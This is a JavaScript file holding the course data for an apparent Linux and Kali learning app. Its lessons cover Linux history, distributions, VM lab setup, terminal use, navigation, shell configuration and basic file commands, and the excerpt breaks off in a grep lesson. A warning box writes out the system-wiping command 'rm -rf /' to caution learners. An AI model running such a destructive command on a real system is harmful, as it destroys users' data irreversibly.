// ============================================================
//  KaliMaster Pro — Complete Course Application
//  All course data, rendering, and interactivity in one file
// ============================================================

// ==================== COURSE DATA ====================
const courseData = [
  // ─── MODULE 1 ────────────────────────────────────────
  {
    id: 'm1',
    number: 1,
    title: 'Introduction to Linux',
    desc: 'Understand what Linux is, its history, distributions, and why it is the backbone of cybersecurity.',
    icon: '🐧',
    lessons: [
      {
        id: 'l1-1',
        title: 'What is Linux?',
        duration: '12 min',
        difficulty: 'Beginner',
        content: `
<h2>What is Linux?</h2>
<p>Linux is a free, open-source operating system kernel created by <strong>Linus Torvalds</strong> in 1991. Unlike Windows or macOS, Linux is built on the principles of transparency, community collaboration, and freedom. The kernel is the core component that communicates between hardware and software, managing resources like CPU, memory, and storage.</p>

<p>When people say "Linux," they usually mean a <strong>Linux distribution</strong> (distro) — a complete operating system that packages the Linux kernel with system utilities, a package manager, a desktop environment, and applications. Examples include Ubuntu, Fedora, Debian, Arch Linux, and Kali Linux.</p>

<h2>History of Linux</h2>
<p>Linux's roots trace back to <strong>UNIX</strong>, an operating system developed in the 1970s at AT&T's Bell Labs. In 1983, Richard Stallman launched the <strong>GNU Project</strong> to create a free UNIX-like OS. By 1991, most of the GNU system was complete except for the kernel. Linus Torvalds filled that gap by releasing the Linux kernel, which combined with GNU tools to form a full OS — often called <strong>GNU/Linux</strong>.</p>

<h3>Key Milestones</h3>
<ul>
  <li><strong>1991</strong> — Linus Torvalds releases Linux 0.01</li>
  <li><strong>1992</strong> — Linux relicensed under GPL, enabling widespread adoption</li>
  <li><strong>1993</strong> — Debian and Slackware, the first major distros, are released</li>
  <li><strong>2004</strong> — Ubuntu launches, making Linux user-friendly</li>
  <li><strong>2013</strong> — Kali Linux released by Offensive Security</li>
  <li><strong>Today</strong> — Linux powers 96.3% of the world's top 1 million servers, all Android phones, and most IoT devices</li>
</ul>

<h2>Why Linux for Cybersecurity?</h2>
<p>Linux dominates the cybersecurity world for several important reasons:</p>
<ul>
  <li><strong>Open Source</strong> — You can inspect, modify, and audit every line of code</li>
  <li><strong>Powerful CLI</strong> — The command-line interface gives unmatched control and automation capabilities</li>
  <li><strong>Tool Ecosystem</strong> — Most hacking and security tools are built for Linux first</li>
  <li><strong>Server Dominance</strong> — Understanding Linux means understanding the systems you'll test and protect</li>
  <li><strong>Customizability</strong> — You can strip it down to only what you need, ideal for security operations</li>
  <li><strong>Stability & Performance</strong> — Linux runs for years without needing a reboot</li>
</ul>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Pro Tip</div>
    <div class="text">Every serious cybersecurity professional must be proficient in Linux. It is not optional — it is foundational to your career in ethical hacking, penetration testing, and security engineering.</div>
  </div>
</div>

<h2>Linux vs Windows vs macOS</h2>
<table class="command-table">
  <thead>
    <tr><th>Feature</th><th>Linux</th><th>Windows</th><th>macOS</th></tr>
  </thead>
  <tbody>
    <tr><td>Source Code</td><td>Open Source</td><td>Proprietary</td><td>Partially Open (Darwin)</td></tr>
    <tr><td>Cost</td><td>Free</td><td>Paid License</td><td>Free (with Apple hardware)</td></tr>
    <tr><td>Security</td><td>Highly Secure</td><td>Frequent Vulnerabilities</td><td>Secure</td></tr>
    <tr><td>CLI Power</td><td>Extremely Powerful</td><td>PowerShell (improving)</td><td>Strong (UNIX-based)</td></tr>
    <tr><td>Hacking Tools</td><td>Native Support</td><td>Limited</td><td>Some Support</td></tr>
    <tr><td>Server Usage</td><td>96%+ of servers</td><td>~3% of servers</td><td>Rare</td></tr>
    <tr><td>Customization</td><td>Unlimited</td><td>Limited</td><td>Limited</td></tr>
  </tbody>
</table>
`
      },
      {
        id: 'l1-2',
        title: 'Linux Distributions Overview',
        duration: '10 min',
        difficulty: 'Beginner',
        content: `
<h2>What is a Linux Distribution?</h2>
<p>A Linux distribution (distro) is a complete operating system built around the Linux kernel. Each distro packages the kernel with different system tools, package managers, desktop environments, and default applications to serve different purposes.</p>

<p>Think of the Linux kernel as a car engine — distributions are the complete cars built around that engine, each with different body styles, features, and target audiences.</p>

<h2>Major Distribution Families</h2>
<h3>Debian Family</h3>
<p>Debian is one of the oldest and most stable distributions. Its package manager is <code>APT</code> (Advanced Package Tool) and it uses <code>.deb</code> packages.</p>
<ul>
  <li><strong>Debian</strong> — Rock-solid stability, ideal for servers</li>
  <li><strong>Ubuntu</strong> — User-friendly, great for beginners, based on Debian</li>
  <li><strong>Kali Linux</strong> — Purpose-built for penetration testing, based on Debian</li>
  <li><strong>Linux Mint</strong> — Clean, traditional desktop experience</li>
  <li><strong>Parrot OS</strong> — Security-focused alternative to Kali</li>
</ul>

<h3>Red Hat Family</h3>
<p>Uses <code>RPM</code> packages and <code>DNF</code>/<code>YUM</code> package managers. Enterprise-oriented.</p>
<ul>
  <li><strong>Red Hat Enterprise Linux (RHEL)</strong> — Commercial enterprise Linux</li>
  <li><strong>Fedora</strong> — Cutting-edge features, community-driven</li>
  <li><strong>CentOS Stream</strong> — Community version of RHEL</li>
  <li><strong>Rocky Linux</strong> — RHEL-compatible, community enterprise OS</li>
</ul>

<h3>Arch Family</h3>
<p>Rolling release model. Uses <code>pacman</code> package manager. Minimal by default, build from the ground up.</p>
<ul>
  <li><strong>Arch Linux</strong> — DIY, full control, learn-everything approach</li>
  <li><strong>Manjaro</strong> — User-friendly Arch-based distro</li>
  <li><strong>BlackArch</strong> — Arch-based, security tools collection</li>
</ul>

<h2>Choosing the Right Distro</h2>
<table class="command-table">
  <thead>
    <tr><th>Purpose</th><th>Recommended Distro</th><th>Why</th></tr>
  </thead>
  <tbody>
    <tr><td>Ethical Hacking</td><td><code>Kali Linux</code></td><td>600+ pre-installed security tools</td></tr>
    <tr><td>Learning Linux</td><td><code>Ubuntu</code></td><td>Beginner-friendly, huge community</td></tr>
    <tr><td>Server Admin</td><td><code>Debian</code> / <code>Rocky</code></td><td>Stability and long-term support</td></tr>
    <tr><td>Privacy & Anonymity</td><td><code>Tails</code> / <code>Whonix</code></td><td>Built-in Tor and encryption</td></tr>
    <tr><td>Advanced Learning</td><td><code>Arch Linux</code></td><td>Build your OS from scratch</td></tr>
  </tbody>
</table>

<div class="info-box note">
  <span class="icon">📘</span>
  <div class="content">
    <div class="title">Course Focus</div>
    <div class="text">This course primarily uses <strong>Kali Linux</strong> for hacking modules and <strong>Ubuntu/Debian</strong> for Linux fundamentals. The commands and concepts apply broadly to all Debian-based distributions.</div>
  </div>
</div>
`
      },
      {
        id: 'l1-3',
        title: 'Installation & Virtual Machines',
        duration: '15 min',
        difficulty: 'Beginner',
        content: `
<h2>Setting Up Your Lab Environment</h2>
<p>Before diving into Linux and ethical hacking, you need a proper lab environment. We recommend using <strong>virtual machines</strong> (VMs) so you can safely experiment without affecting your host system.</p>

<h2>What is a Virtual Machine?</h2>
<p>A virtual machine is a software-based computer that runs inside your physical computer. It has its own operating system, memory, storage, and network — all isolated from your main system. This is critical for security testing because you can break things without consequences.</p>

<h2>Recommended Virtualization Software</h2>
<ul>
  <li><strong>VirtualBox</strong> (Free, Open Source) — Best for beginners, cross-platform</li>
  <li><strong>VMware Workstation Player</strong> (Free for personal use) — Better performance, professional features</li>
  <li><strong>VMware Workstation Pro</strong> (Paid) — Snapshots, clones, advanced networking</li>
</ul>

<h2>Installing VirtualBox</h2>
<p>Follow these steps to install VirtualBox on your system:</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">Steps</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre>1. Visit https://www.virtualbox.org/wiki/Downloads
2. Download the installer for your host OS (Windows/macOS/Linux)
3. Run the installer and follow the wizard
4. Install the VirtualBox Extension Pack for USB 3.0 and other features
5. Restart your computer if prompted</pre></div></div>

<h2>Downloading Kali Linux</h2>
<p>Kali Linux offers pre-built VM images that work out of the box:</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">Steps</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre>1. Visit https://www.kali.org/get-kali/
2. Choose "Virtual Machines" tab
3. Download the VirtualBox (64-bit) image
4. Extract the downloaded .7z file
5. Open VirtualBox → File → Import Appliance
6. Select the .ova file and import
7. Default credentials: kali / kali</pre></div></div>

<h2>Recommended VM Settings</h2>
<table class="command-table">
  <thead>
    <tr><th>Setting</th><th>Minimum</th><th>Recommended</th></tr>
  </thead>
  <tbody>
    <tr><td>RAM</td><td>2 GB</td><td>4 GB</td></tr>
    <tr><td>CPU Cores</td><td>1</td><td>2-4</td></tr>
    <tr><td>Disk Space</td><td>20 GB</td><td>50 GB</td></tr>
    <tr><td>Network</td><td>NAT</td><td>NAT + Host-Only</td></tr>
    <tr><td>Video Memory</td><td>16 MB</td><td>128 MB</td></tr>
  </tbody>
</table>

<h2>First Boot Commands</h2>
<p>After starting your Kali Linux VM, open a terminal and run these initial setup commands:</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Update the package list</span>
<span class="command">sudo apt update</span>

<span class="comment"># Upgrade all installed packages</span>
<span class="command">sudo apt upgrade -y</span>

<span class="comment"># Install VirtualBox Guest Additions for better integration</span>
<span class="command">sudo apt install -y virtualbox-guest-x11</span>

<span class="comment"># Change the default password</span>
<span class="command">passwd</span>

<span class="comment"># Check your IP address</span>
<span class="command">ip addr show</span></pre></div></div>

<div class="info-box warning">
  <span class="icon">⚠️</span>
  <div class="content">
    <div class="title">Important: Legal Disclaimer</div>
    <div class="text">Only use hacking tools and techniques on systems you own or have explicit written permission to test. Unauthorized access to computer systems is illegal under laws like the Computer Fraud and Abuse Act (CFAA). Always practice in your own lab environment.</div>
  </div>
</div>
`
      }
    ]
  },

  // ─── MODULE 2 ────────────────────────────────────────
  {
    id: 'm2',
    number: 2,
    title: 'The Terminal & Shell',
    desc: 'Master the Linux terminal, understand shells, and learn to navigate your system with confidence.',
    icon: '💻',
    lessons: [
      {
        id: 'l2-1',
        title: 'Introduction to the Terminal',
        duration: '10 min',
        difficulty: 'Beginner',
        content: `
<h2>The Terminal: Your Most Powerful Tool</h2>
<p>The terminal (also called console or command-line interface/CLI) is where the real power of Linux lies. While graphical interfaces are convenient, the terminal gives you <strong>direct, unrestricted control</strong> over every aspect of your system. As a hacker or security professional, you'll spend most of your time here.</p>

<h2>Terminal vs Shell vs Console</h2>
<ul>
  <li><strong>Terminal Emulator</strong> — The application window that displays text (e.g., GNOME Terminal, Konsole, Terminator)</li>
  <li><strong>Shell</strong> — The program that interprets and executes your commands (e.g., Bash, Zsh, Fish)</li>
  <li><strong>Console</strong> — Historically, the physical terminal; now often used interchangeably with "terminal"</li>
</ul>

<h2>Common Shell Types</h2>
<table class="command-table">
  <thead>
    <tr><th>Shell</th><th>Full Name</th><th>Description</th></tr>
  </thead>
  <tbody>
    <tr><td><code>bash</code></td><td>Bourne Again Shell</td><td>Default on most Linux distros, most widely used</td></tr>
    <tr><td><code>zsh</code></td><td>Z Shell</td><td>Feature-rich, default on Kali Linux & macOS</td></tr>
    <tr><td><code>sh</code></td><td>Bourne Shell</td><td>Original UNIX shell, minimal features</td></tr>
    <tr><td><code>fish</code></td><td>Friendly Interactive Shell</td><td>User-friendly with auto-suggestions</td></tr>
    <tr><td><code>dash</code></td><td>Debian Almquist Shell</td><td>Fast, minimal, used for system scripts</td></tr>
  </tbody>
</table>

<h2>Essential Terminal Shortcuts</h2>
<table class="command-table">
  <thead>
    <tr><th>Shortcut</th><th>Action</th></tr>
  </thead>
  <tbody>
    <tr><td><code>Ctrl + C</code></td><td>Cancel/Kill the current command</td></tr>
    <tr><td><code>Ctrl + Z</code></td><td>Suspend (pause) the current process</td></tr>
    <tr><td><code>Ctrl + D</code></td><td>Log out / Close terminal</td></tr>
    <tr><td><code>Ctrl + L</code></td><td>Clear the screen</td></tr>
    <tr><td><code>Ctrl + A</code></td><td>Move cursor to beginning of line</td></tr>
    <tr><td><code>Ctrl + E</code></td><td>Move cursor to end of line</td></tr>
    <tr><td><code>Ctrl + R</code></td><td>Search command history (reverse search)</td></tr>
    <tr><td><code>Ctrl + U</code></td><td>Delete from cursor to beginning of line</td></tr>
    <tr><td><code>Ctrl + K</code></td><td>Delete from cursor to end of line</td></tr>
    <tr><td><code>Tab</code></td><td>Auto-complete commands, files, directories</td></tr>
    <tr><td><code>↑ / ↓</code></td><td>Browse command history</td></tr>
  </tbody>
</table>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Check which shell you are using</span>
<span class="command">echo $SHELL</span>
<span class="output">/bin/zsh</span>

<span class="comment"># List all available shells</span>
<span class="command">cat /etc/shells</span>

<span class="comment"># Switch to a different shell</span>
<span class="command">chsh -s /bin/bash</span>

<span class="comment"># Check the shell version</span>
<span class="command">bash --version</span>

<span class="comment"># View command history</span>
<span class="command">history</span>

<span class="comment"># Run a specific command from history (e.g., command #42)</span>
<span class="command">!42</span>

<span class="comment"># Run the last command again</span>
<span class="command">!!</span></pre></div></div>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Speed Tip</div>
    <div class="text">Use <code>Ctrl + R</code> and start typing to search through your command history. This is one of the most time-saving shortcuts. Press <code>Enter</code> to execute or <code>Ctrl + G</code> to cancel.</div>
  </div>
</div>
`
      },
      {
        id: 'l2-2',
        title: 'Navigating the File System',
        duration: '14 min',
        difficulty: 'Beginner',
        content: `
<h2>The Linux File System Hierarchy</h2>
<p>Linux organizes everything in a single tree structure starting from the root directory <code>/</code>. Unlike Windows which uses drive letters (C:\\, D:\\), Linux has one unified hierarchy. Everything — files, devices, processes — is represented as a file.</p>

<h2>Key Directories</h2>
<table class="command-table">
  <thead>
    <tr><th>Directory</th><th>Purpose</th></tr>
  </thead>
  <tbody>
    <tr><td><code>/</code></td><td>Root directory — top of the file system tree</td></tr>
    <tr><td><code>/home</code></td><td>User home directories (e.g., /home/kali)</td></tr>
    <tr><td><code>/root</code></td><td>Home directory of the root user</td></tr>
    <tr><td><code>/etc</code></td><td>System configuration files</td></tr>
    <tr><td><code>/var</code></td><td>Variable data — logs, databases, mail, spools</td></tr>
    <tr><td><code>/tmp</code></td><td>Temporary files (cleared on reboot)</td></tr>
    <tr><td><code>/bin</code></td><td>Essential user binaries (ls, cp, cat, etc.)</td></tr>
    <tr><td><code>/sbin</code></td><td>System binaries (iptables, fdisk, reboot)</td></tr>
    <tr><td><code>/usr</code></td><td>User programs, libraries, documentation</td></tr>
    <tr><td><code>/opt</code></td><td>Optional/third-party software</td></tr>
    <tr><td><code>/dev</code></td><td>Device files (hard drives, USBs, terminals)</td></tr>
    <tr><td><code>/proc</code></td><td>Virtual filesystem with process/kernel info</td></tr>
    <tr><td><code>/sys</code></td><td>Virtual filesystem for kernel/device info</td></tr>
    <tr><td><code>/boot</code></td><td>Boot loader files, kernel images</td></tr>
    <tr><td><code>/lib</code></td><td>Shared libraries needed by binaries in /bin and /sbin</td></tr>
    <tr><td><code>/mnt</code></td><td>Temporary mount points for file systems</td></tr>
    <tr><td><code>/media</code></td><td>Auto-mounted removable media (USB, CD)</td></tr>
  </tbody>
</table>

<h2>Navigation Commands</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Print current working directory</span>
<span class="command">pwd</span>
<span class="output">/home/kali</span>

<span class="comment"># List files in current directory</span>
<span class="command">ls</span>

<span class="comment"># List with details (permissions, size, date)</span>
<span class="command">ls -la</span>

<span class="comment"># List with human-readable file sizes</span>
<span class="command">ls -lh</span>

<span class="comment"># List files sorted by modification time</span>
<span class="command">ls -lt</span>

<span class="comment"># Change directory</span>
<span class="command">cd /etc</span>

<span class="comment"># Go to home directory</span>
<span class="command">cd ~</span>
<span class="comment"># or simply</span>
<span class="command">cd</span>

<span class="comment"># Go up one directory</span>
<span class="command">cd ..</span>

<span class="comment"># Go up two directories</span>
<span class="command">cd ../..</span>

<span class="comment"># Go to previous directory</span>
<span class="command">cd -</span>

<span class="comment"># Show directory tree structure</span>
<span class="command">tree -L 2</span>

<span class="comment"># Display disk usage of a directory</span>
<span class="command">du -sh /var/log</span></pre></div></div>

<h2>Path Types</h2>
<ul>
  <li><strong>Absolute Path</strong> — Starts from root: <code>/home/kali/Documents/report.txt</code></li>
  <li><strong>Relative Path</strong> — Relative to current directory: <code>./Documents/report.txt</code> or <code>../Downloads/file.zip</code></li>
</ul>

<h3>Special Path Symbols</h3>
<table class="command-table">
  <thead>
    <tr><th>Symbol</th><th>Meaning</th></tr>
  </thead>
  <tbody>
    <tr><td><code>.</code></td><td>Current directory</td></tr>
    <tr><td><code>..</code></td><td>Parent directory</td></tr>
    <tr><td><code>~</code></td><td>Home directory of current user</td></tr>
    <tr><td><code>/</code></td><td>Root directory</td></tr>
    <tr><td><code>-</code></td><td>Previous directory (with cd)</td></tr>
  </tbody>
</table>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Tab Completion</div>
    <div class="text">Press <code>Tab</code> while typing a path to auto-complete file and directory names. Press <code>Tab</code> twice to see all possible completions if multiple matches exist. This dramatically speeds up navigation.</div>
  </div>
</div>
`
      },
      {
        id: 'l2-3',
        title: 'Shell Configuration & Customization',
        duration: '10 min',
        difficulty: 'Beginner',
        content: `
<h2>Shell Configuration Files</h2>
<p>Your shell reads configuration files on startup to set up your environment. Knowing these files is essential for customizing your workflow.</p>

<h3>Bash Configuration Files</h3>
<table class="command-table">
  <thead>
    <tr><th>File</th><th>When Loaded</th><th>Purpose</th></tr>
  </thead>
  <tbody>
    <tr><td><code>~/.bashrc</code></td><td>Interactive non-login shell</td><td>Aliases, functions, prompt customization</td></tr>
    <tr><td><code>~/.bash_profile</code></td><td>Login shell</td><td>Environment variables, PATH setup</td></tr>
    <tr><td><code>~/.bash_logout</code></td><td>On logout</td><td>Cleanup commands</td></tr>
    <tr><td><code>/etc/bash.bashrc</code></td><td>All users</td><td>System-wide bash settings</td></tr>
    <tr><td><code>/etc/profile</code></td><td>All login shells</td><td>System-wide environment</td></tr>
  </tbody>
</table>

<h2>Environment Variables</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View all environment variables</span>
<span class="command">env</span>

<span class="comment"># View a specific variable</span>
<span class="command">echo $PATH</span>
<span class="command">echo $HOME</span>
<span class="command">echo $USER</span>

<span class="comment"># Set a temporary variable (current session only)</span>
<span class="command">export MY_VAR="hello"</span>

<span class="comment"># Make it permanent — add to ~/.bashrc</span>
<span class="command">echo 'export MY_VAR="hello"' >> ~/.bashrc</span>

<span class="comment"># Reload the configuration</span>
<span class="command">source ~/.bashrc</span>

<span class="comment"># Add a directory to PATH</span>
<span class="command">export PATH="$PATH:/opt/mytools/bin"</span></pre></div></div>

<h2>Creating Aliases</h2>
<p>Aliases let you create shortcuts for long or frequently used commands:</p>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Create aliases (add these to ~/.bashrc for permanence)</span>
<span class="command">alias ll='ls -la'</span>
<span class="command">alias la='ls -A'</span>
<span class="command">alias cls='clear'</span>
<span class="command">alias update='sudo apt update && sudo apt upgrade -y'</span>
<span class="command">alias ports='netstat -tulanp'</span>
<span class="command">alias myip='curl ifconfig.me'</span>

<span class="comment"># View all current aliases</span>
<span class="command">alias</span>

<span class="comment"># Remove an alias</span>
<span class="command">unalias ll</span></pre></div></div>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Power User Tip</div>
    <div class="text">Create a <code>~/.bash_aliases</code> file for organizing your aliases separately. Most default <code>.bashrc</code> files will automatically source this file if it exists.</div>
  </div>
</div>
`
      }
    ]
  },

  // ─── MODULE 3 ────────────────────────────────────────
  {
    id: 'm3',
    number: 3,
    title: 'Essential Linux Commands',
    desc: 'Learn the core commands every hacker must know — file operations, text processing, searching, and more.',
    icon: '⌨️',
    lessons: [
      {
        id: 'l3-1',
        title: 'File & Directory Operations',
        duration: '15 min',
        difficulty: 'Beginner',
        content: `
<h2>Creating Files & Directories</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Create an empty file</span>
<span class="command">touch myfile.txt</span>

<span class="comment"># Create multiple files at once</span>
<span class="command">touch file1.txt file2.txt file3.txt</span>

<span class="comment"># Create a directory</span>
<span class="command">mkdir projects</span>

<span class="comment"># Create nested directories (parent + child)</span>
<span class="command">mkdir -p projects/webapp/src</span>

<span class="comment"># Create a file with content</span>
<span class="command">echo "Hello, Hacker!" > greeting.txt</span>

<span class="comment"># Append content to a file</span>
<span class="command">echo "Another line" >> greeting.txt</span></pre></div></div>

<h2>Copying, Moving & Renaming</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Copy a file</span>
<span class="command">cp source.txt destination.txt</span>

<span class="comment"># Copy a file to a directory</span>
<span class="command">cp report.txt /home/kali/Documents/</span>

<span class="comment"># Copy a directory recursively</span>
<span class="command">cp -r project/ project_backup/</span>

<span class="comment"># Copy with verbose output</span>
<span class="command">cp -rv src/ dest/</span>

<span class="comment"># Move (or rename) a file</span>
<span class="command">mv oldname.txt newname.txt</span>

<span class="comment"># Move a file to another directory</span>
<span class="command">mv report.txt ~/Documents/</span>

<span class="comment"># Move multiple files to a directory</span>
<span class="command">mv file1.txt file2.txt file3.txt ~/backup/</span></pre></div></div>

<h2>Deleting Files & Directories</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Remove a file</span>
<span class="command">rm file.txt</span>

<span class="comment"># Remove with confirmation prompt</span>
<span class="command">rm -i important.txt</span>

<span class="comment"># Remove a directory and all its contents</span>
<span class="command">rm -rf old_project/</span>

<span class="comment"># Remove an empty directory</span>
<span class="command">rmdir empty_folder/</span>

<span class="comment"># Force remove without prompts</span>
<span class="command">rm -f unwanted.txt</span></pre></div></div>

<div class="info-box danger">
  <span class="icon">🔴</span>
  <div class="content">
    <div class="title">Critical Warning</div>
    <div class="text">The command <code>rm -rf /</code> will permanently delete your entire system. There is NO recycle bin in Linux. Always double-check your <code>rm</code> commands, especially when using <code>-rf</code> flags. Consider using <code>rm -ri</code> for interactive confirmation.</div>
  </div>
</div>

<h2>File Information Commands</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Determine file type</span>
<span class="command">file document.pdf</span>
<span class="output">document.pdf: PDF document, version 1.4</span>

<span class="comment"># Get file size and metadata</span>
<span class="command">stat myfile.txt</span>

<span class="comment"># Count lines, words, and characters</span>
<span class="command">wc myfile.txt</span>
<span class="output">  42  318 2043 myfile.txt</span>

<span class="comment"># Count lines only</span>
<span class="command">wc -l myfile.txt</span>

<span class="comment"># Display file size in human-readable format</span>
<span class="command">ls -lh myfile.txt</span>

<span class="comment"># Find all files of a specific type</span>
<span class="command">find /home -name "*.txt" -type f</span></pre></div></div>

<h2>Wildcards & Globbing</h2>
<table class="command-table">
  <thead>
    <tr><th>Wildcard</th><th>Meaning</th><th>Example</th></tr>
  </thead>
  <tbody>
    <tr><td><code>*</code></td><td>Matches any characters (zero or more)</td><td><code>ls *.txt</code> — all .txt files</td></tr>
    <tr><td><code>?</code></td><td>Matches exactly one character</td><td><code>ls file?.txt</code> — file1.txt, fileA.txt</td></tr>
    <tr><td><code>[abc]</code></td><td>Matches any one character in set</td><td><code>ls file[123].txt</code></td></tr>
    <tr><td><code>[a-z]</code></td><td>Matches any character in range</td><td><code>ls [a-z]*.conf</code></td></tr>
    <tr><td><code>{a,b}</code></td><td>Brace expansion — matches any option</td><td><code>cp file.{txt,bak}</code></td></tr>
  </tbody>
</table>
`
      },
      {
        id: 'l3-2',
        title: 'Viewing & Editing Files',
        duration: '14 min',
        difficulty: 'Beginner',
        content: `
<h2>Viewing File Contents</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Display entire file contents</span>
<span class="command">cat file.txt</span>

<span class="comment"># Display with line numbers</span>
<span class="command">cat -n file.txt</span>

<span class="comment"># Concatenate multiple files</span>
<span class="command">cat file1.txt file2.txt > combined.txt</span>

<span class="comment"># View file page by page (scroll with Space, quit with q)</span>
<span class="command">less file.txt</span>

<span class="comment"># View file page by page (forward only)</span>
<span class="command">more file.txt</span>

<span class="comment"># Display first 10 lines</span>
<span class="command">head file.txt</span>

<span class="comment"># Display first 20 lines</span>
<span class="command">head -n 20 file.txt</span>

<span class="comment"># Display last 10 lines</span>
<span class="command">tail file.txt</span>

<span class="comment"># Display last 50 lines</span>
<span class="command">tail -n 50 file.txt</span>

<span class="comment"># Follow a file in real-time (great for logs)</span>
<span class="command">tail -f /var/log/syslog</span>

<span class="comment"># Display contents in reverse</span>
<span class="command">tac file.txt</span></pre></div></div>

<h2>Text Editors</h2>
<h3>Nano — The Beginner-Friendly Editor</h3>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Open a file in nano</span>
<span class="command">nano myfile.txt</span>

<span class="comment"># Nano shortcuts (shown at bottom of screen):</span>
<span class="output">Ctrl + O  → Save file</span>
<span class="output">Ctrl + X  → Exit nano</span>
<span class="output">Ctrl + K  → Cut line</span>
<span class="output">Ctrl + U  → Paste line</span>
<span class="output">Ctrl + W  → Search</span>
<span class="output">Ctrl + G  → Help</span>
<span class="output">Alt  + U  → Undo</span></pre></div></div>

<h3>Vim — The Power User's Editor</h3>
<p>Vim is the editor of choice for experienced Linux users. It has a steep learning curve but offers unmatched efficiency once mastered.</p>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Open a file in vim</span>
<span class="command">vim myfile.txt</span>

<span class="comment"># Vim has THREE main modes:</span>
<span class="output">Normal Mode  → Navigate, delete, copy (press Esc to enter)</span>
<span class="output">Insert Mode  → Type text (press i, a, or o to enter)</span>
<span class="output">Command Mode → Save, quit, search (press : to enter)</span>

<span class="comment"># Essential Vim commands:</span>
<span class="output">i          → Enter Insert Mode (before cursor)</span>
<span class="output">a          → Enter Insert Mode (after cursor)</span>
<span class="output">Esc        → Return to Normal Mode</span>
<span class="output">:w         → Save file</span>
<span class="output">:q         → Quit vim</span>
<span class="output">:wq        → Save and quit</span>
<span class="output">:q!        → Quit without saving</span>
<span class="output">dd         → Delete entire line</span>
<span class="output">yy         → Copy (yank) line</span>
<span class="output">p          → Paste</span>
<span class="output">u          → Undo</span>
<span class="output">Ctrl + r   → Redo</span>
<span class="output">/search    → Search forward</span>
<span class="output">n          → Next search result</span>
<span class="output">:set number → Show line numbers</span></pre></div></div>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Editor Choice</div>
    <div class="text">Start with <code>nano</code> while learning, then gradually adopt <code>vim</code> as you get more comfortable. Run <code>vimtutor</code> in the terminal for an interactive Vim tutorial built into your system.</div>
  </div>
</div>
`
      },
      {
        id: 'l3-3',
        title: 'Searching & Filtering Text',
        duration: '16 min',
        difficulty: 'Intermediate',
        content: `
<h2>grep — Pattern Searching</h2>
<p><code>grep</code> (Global Regular Expression Print) is one of the most powerful and frequently used commands. It searches text for patterns and is essential for log analysis, file searching, and data extraction.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Search for a string in a file</span>
<span class="command">grep "error" /var/log/syslog</span>

<span class="comment"># Case-insensitive search</span>
<span class="command">grep -i "warning" logfile.txt</span>

